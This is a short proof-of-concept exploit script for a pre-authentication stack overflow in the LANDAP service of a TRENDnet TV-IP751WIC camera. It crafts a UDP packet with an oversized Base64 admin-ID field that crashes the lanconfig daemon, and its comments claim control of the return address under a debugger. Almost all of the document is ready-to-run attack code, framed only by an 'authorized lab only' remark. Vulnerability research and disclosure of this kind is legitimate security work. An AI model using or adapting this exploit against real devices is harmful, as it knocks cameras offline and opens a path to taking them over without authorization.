#!/bin/sh
# PoC: TRENDnet TV-IP751WIC v1.03.03 - lanconfig LANDAP pre-auth stack overflow
# Usage: python3 poc.sh <host> [port] [decoded_size]
#   <host>         IP of the camera (authorized lab only)
#   [port]         LANDAP UDP port, default 62976
#   [decoded_size] decoded payload size, default 512 (>= ~500 crashes; 88 = benign control)
# Effect: with decoded_size >= 500 the lanconfig daemon dies with SIGSEGV
#         (saved return address overwrite; PC/RA control shown under gdb).
python3 - "$@" << 'PYEOF'
import socket, sys, base64

target = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 62976
size = int(sys.argv[3]) if len(sys.argv) > 3 else 512

payload = base64.b64encode(b"A" * size)

pkt = bytearray()
pkt += b"\xfd\xfd"                    # LANDAP magic
pkt += b"\x00\x01"                    # sequence id
pkt += b"\xa2\x00"                    # opcode 0xA2 -> landap_authentication()
pkt += b"\xff\xff\xff\xff\xff\xff"    # destination MAC = broadcast (passes filter)
pkt += b"\x00\x11\x22\x33\x44\x55"    # source MAC
pkt += b"\x00\x00\x00\x00"            # padding to offset 0x16
assert len(pkt) == 0x16
pkt += payload + b"\x00"              # admin-ID Base64 field (decoded -> 64-byte stack buffer)
while len(pkt) < 0x56:
    pkt += b"\x00"
pkt += b"AAAA" + b"\x00"              # password field

s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.settimeout(3)
s.sendto(bytes(pkt), (target, port))
print("[*] sent %d bytes (decoded %d) to %s:%d" % (len(pkt), size, target, port))
try:
    data, addr = s.recvfrom(4096)
    print("[*] reply %d bytes: %s" % (len(data), data[:24].hex()))
    print("[*] daemon still alive (authentication-failure reply) - use size >= 500 to crash")
except socket.timeout:
    print("[*] no reply (daemon crashed or silent)")
PYEOF
